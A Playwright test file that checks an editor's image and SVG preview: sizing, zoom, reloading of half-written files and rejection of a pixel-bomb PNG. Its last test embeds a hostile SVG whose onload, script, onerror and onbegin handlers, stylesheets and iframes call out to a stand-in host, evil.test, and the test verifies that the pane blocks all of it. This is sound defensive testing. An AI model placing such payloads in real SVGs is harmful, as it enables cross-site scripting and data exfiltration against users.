/**
 * Pictures (folio-d64.9, ADR 0875) in the real page: an image file served from the document's folder, the way the app does it, and an SVG
 * document drawn from its text. Sizes, zoom, live updates, files that are half written or claim too many pixels, and hostile SVG.
 */
import { crc32, deflateSync } from 'node:zlib';
import { expect, test, type Page } from '@playwright/test';
import type { ImageShowPayload } from '../../src/bridge/protocol';
import { type EditorPage, openEditorPage, waitRendered } from './harness';

const FOLDER = 'https://doc-0123456789abcdef.folio.invalid/';
const PANE = '#folio-preview';
const PICTURE = `${PANE} .folio-image-picture`;
const NOTE = `${PANE} .folio-image-note`;
const SCALE = `${PANE} .folio-image-scale`;

/** A PNG of one grey, 1 bit per pixel, so that even a huge one is a small file. */
function png(width: number, height: number, white = false): Buffer {
  const chunk = (type: string, data: Buffer): Buffer => {
    const body = Buffer.concat([Buffer.from(type, 'latin1'), data]);
    const out = Buffer.alloc(body.length + 8);
    out.writeUInt32BE(data.length, 0);
    body.copy(out, 4);
    out.writeUInt32BE(crc32(body), body.length + 4);
    return out;
  };
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header.set([1, 0, 0, 0, 0], 8);
  const row = Buffer.alloc(1 + Math.ceil(width / 8), white ? 0xff : 0);
  row[0] = 0;
  const rows = Buffer.concat(Array.from({ length: height }, () => row));
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', header), chunk('IDAT', deflateSync(rows)), chunk('IEND', Buffer.alloc(0))]);
}

const emit = (page: Page, type: string, payload: unknown): Promise<void> => page.evaluate(([t, p]) => window.__folioHost.emit(t, p), [type, payload] as const);

async function settled(page: Page): Promise<void> {
  await expect(page.locator('html')).toHaveAttribute('data-folio-render-state', 'complete');
  await page.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
}

/** A page with an open document; `files` is what the document's folder serves, by the address's query. */
async function start(page: Page, languageId: string, content: string, files: Map<string, Buffer> = new Map(), mode = 'rendered'): Promise<EditorPage> {
  const env = await openEditorPage(page, {
    serve: (url) => {
      const body = url.origin + '/' === FOLDER ? files.get(url.searchParams.get('v') ?? '') : undefined;
      return body === undefined ? undefined : { body, contentType: 'image/png' };
    },
  });
  const reply = await page.evaluate((p) => window.__folioHost.request('doc.open', p), {
    docId: 'd1', displayName: 'a', languageId, newLineEol: 'lf', content, version: 1, readOnly: languageId === 'image', contentPolicy: { resourceBase: FOLDER, remoteAllowed: false },
  });
  expect(reply.error).toBeUndefined();
  await waitRendered(page, 1);
  await emit(page, 'view.setMode', { docId: 'd1', mode });
  return env;
}

async function show(page: Page, version: string, file: Partial<ImageShowPayload> = {}): Promise<void> {
  await emit(page, 'image.show', { docId: 'd1', name: 'shot.png', url: `${FOLDER}shot.png?v=${version}`, format: 'PNG', bytes: 3000, maxBytes: 67108874, complete: true, ...file });
  await settled(page);
}

const size = (page: Page): Promise<{ width: number; height: number; natural: number }> =>
  page.locator(PICTURE).evaluate((i) => ({ width: (i as HTMLImageElement).offsetWidth, height: (i as HTMLImageElement).offsetHeight, natural: (i as HTMLImageElement).naturalWidth }));

const stage = (page: Page): Promise<{ width: number; height: number; scrollWidth: number; scrollHeight: number; left: number; top: number }> =>
  page.locator(`${PANE} .folio-image-stage`).evaluate((s) => ({ width: s.clientWidth, height: s.clientHeight, scrollWidth: s.scrollWidth, scrollHeight: s.scrollHeight, left: s.scrollLeft, top: s.scrollTop }));

test.describe('image view', () => {
  test('fits a large picture, shows a small one at its own size, and zooms with buttons, keys and the wheel', async ({ page }) => {
    const env = await start(page, 'image', '', new Map([['big', png(4000, 1000)], ['small', png(40, 30)]]));
    await show(page, 'big');
    await expect(page.locator(`${PANE} .folio-image-facts`)).toHaveText('4,000 × 1,000 pixels · PNG · 2.9 KB');
    const pane = await stage(page);
    expect(pane.scrollWidth).toBe(pane.width);
    expect(pane.scrollHeight).toBe(pane.height);
    const fitted = await size(page);
    expect(fitted.width).toBeGreaterThan(pane.width - 2);
    expect(fitted.width / fitted.height).toBeCloseTo(4, 1);

    await page.getByRole('button', { name: 'Actual size' }).click();
    await expect(page.locator(SCALE)).toHaveText('100%');
    expect(await size(page)).toMatchObject({ width: 4000, height: 1000 });
    const middle = await stage(page);
    expect(middle.left + middle.width / 2).toBeCloseTo(2000, -1); // the middle of the picture stays in the middle

    await page.getByRole('button', { name: 'Zoom in' }).click();
    await expect(page.locator(SCALE)).toHaveText('110%');
    await page.keyboard.press('ControlOrMeta+Equal');
    await expect(page.locator(SCALE)).toHaveText('125%');
    await page.locator(`${PANE} .folio-image-stage`).hover();
    await page.keyboard.down('Control');
    await page.mouse.wheel(0, 100);
    await page.keyboard.up('Control');
    await expect(page.locator(SCALE)).toHaveText('110%');
    await page.keyboard.press('ControlOrMeta+0');
    await expect(page.locator(SCALE)).toHaveText('100%');

    // The arrow keys scroll it.
    await page.locator(`${PANE} .folio-image-stage`).focus();
    const before = await stage(page);
    // Held as long as a person holds a key: WebKit scrolls while the key is down, and one released at once may not scroll at all.
    await page.keyboard.press('ArrowRight', { delay: 100 });
    await expect.poll(async () => (await stage(page)).left).toBeGreaterThan(before.left);

    await page.getByRole('button', { name: 'Fit to window' }).click();
    const again = await stage(page);
    expect(again.scrollWidth).toBe(again.width);
    await show(page, 'small');
    await expect(page.locator(SCALE)).toHaveText('100%');
    expect(await size(page)).toEqual({ width: 40, height: 30, natural: 40 });
    expect(env.errors).toEqual([]);
    expect(env.blocked).toEqual([]);
  });

  test('a rewritten picture keeps the size and place the reader chose, and a half-written one changes nothing', async ({ page }) => {
    const whole = png(3000, 2000);
    const files = new Map([['1', whole], ['2', whole.subarray(0, whole.length - 30)], ['3', png(3000, 2000, true)], ['4', Buffer.from('not a picture')]]);
    await start(page, 'image', '', files);
    await show(page, '1');
    await page.getByRole('button', { name: 'Actual size' }).click();
    await page.locator(`${PANE} .folio-image-stage`).evaluate((s) => {
      s.scrollTo(700, 900);
    });
    const place = await stage(page);

    await show(page, '2', { complete: false });
    await expect(page.locator(NOTE)).toContainText('last version that could be shown');
    expect(await page.locator(PICTURE).getAttribute('src')).toBe(`${FOLDER}shot.png?v=1`);
    await show(page, '4'); // the header was whole when the host looked, the file is something else now
    expect(await page.locator(PICTURE).getAttribute('src')).toBe(`${FOLDER}shot.png?v=1`);

    await show(page, '3');
    await expect(page.locator(NOTE)).toBeHidden();
    expect(await page.locator(PICTURE).getAttribute('src')).toBe(`${FOLDER}shot.png?v=3`);
    const after = await stage(page);
    expect(Math.abs(after.left - place.left)).toBeLessThan(3);
    expect(Math.abs(after.top - place.top)).toBeLessThan(20); // the note above came and went
  });

  test('a file that claims too many pixels is not decoded, even when the host was told otherwise', async ({ page }) => {
    const bomb = png(12_000, 12_000);
    expect(bomb.length).toBeLessThan(100_000);
    await start(page, 'image', '', new Map([['1', png(40, 30)], ['bomb', bomb]]));
    await show(page, '1');
    await show(page, 'bomb', { width: 40, height: 30 });
    await expect(page.locator(NOTE)).toContainText('12,000 × 12,000 pixels');
    await expect(page.locator(PICTURE)).toHaveCount(0);
    await show(page, '1');
    await expect(page.locator(PICTURE)).toHaveCount(1);
  });

  test('a transparent picture stands on squares', async ({ page }) => {
    await start(page, 'svg', '<svg xmlns="http://www.w3.org/2000/svg" width="300" height="200"/>');
    await settled(page);
    expect(await page.locator(PICTURE).evaluate((i) => getComputedStyle(i).backgroundImage)).toContain('conic-gradient');
  });
});

test.describe('SVG document', () => {
  const drawing = (inside: string): string => `<svg xmlns="http://www.w3.org/2000/svg" width="300" height="200">${inside}</svg>`;

  test('follows the text in Split, and keeps the last drawing while the text is broken', async ({ page }) => {
    const text = drawing('<rect width="300" height="200"/>');
    await start(page, 'svg', text, undefined, 'split');
    await settled(page);
    expect(await size(page)).toMatchObject({ natural: 300 });
    const edit = async (from: string, to: string): Promise<void> => {
      const { version } = (await page.evaluate(() => window.__folioHost.request('doc.getText', { docId: 'd1' }))).payload as { version: number };
      const range = { startLine: 1, startColumn: 1, endLine: 1, endColumn: from.length + 1 };
      const reply = await page.evaluate((p) => window.__folioHost.request('doc.applyEdits', p), { docId: 'd1', baseVersion: version, edits: [{ range, text: to }], reason: 'reload', highlight: false, keepScroll: true });
      expect(reply.error).toBeUndefined();
      await settled(page);
    };
    const broken = text.slice(0, -9);
    await edit(text, broken);
    await expect(page.locator(NOTE)).toContainText('last version that could be shown');
    expect(await size(page)).toMatchObject({ natural: 300 });
    await edit(broken, text.replace('width="300"', 'width="120"'));
    await expect(page.locator(NOTE)).toBeHidden();
    expect(await size(page)).toMatchObject({ natural: 120 });
    // The source is coloured as XML. The editor colours a little after it shows the text, so this waits for it.
    await expect.poll(() => page.locator('.view-line span span').evaluateAll((s) => new Set(s.map((e) => getComputedStyle(e).color)).size)).toBeGreaterThan(1);
  });

  test('runs no script and asks for nothing', async ({ page }) => {
    const attack = "try{parent.__pwned=1;top.__pwned=1}catch(e){}window.__pwned=1;fetch('https://evil.test/fetch')";
    const env = await start(
      page,
      'svg',
      `<?xml version="1.0"?><?xml-stylesheet href="https://evil.test/a.css"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="200" onload="${attack}">
<script>${attack.replaceAll('&', '&amp;')}</script><script href="https://evil.test/a.js"/>
<style>@import url(https://evil.test/b.css); rect { fill: url(https://evil.test/fill.svg#x) }</style>
<image href="https://evil.test/x.png" width="10" height="10"/><image xlink:href="${FOLDER}shot.png?v=1" width="10" height="10"/>
<use href="https://evil.test/u.svg#a"/><animate onbegin="${attack}" attributeName="x" dur="1s"/>
<foreignObject width="100" height="100"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://evil.test/frame"/><img xmlns="http://www.w3.org/1999/xhtml" src="https://evil.test/i.png" onerror="${attack}"/></foreignObject>
<rect width="300" height="200"/></svg>`,
      new Map([['1', png(4, 4)]]),
    );
    await settled(page);
    expect(await size(page)).toMatchObject({ natural: 300 });
    await page.locator(PICTURE).click();
    await page.waitForTimeout(300);
    expect(await page.evaluate(() => '__pwned' in window)).toBe(false);
    expect(await page.locator(`${PANE} svg, ${PANE} script, ${PANE} iframe`).count()).toBe(0);
    expect(env.blocked).toEqual([]);
    expect(env.served).toEqual([]);
    expect(env.errors).toEqual([]);
  });
});
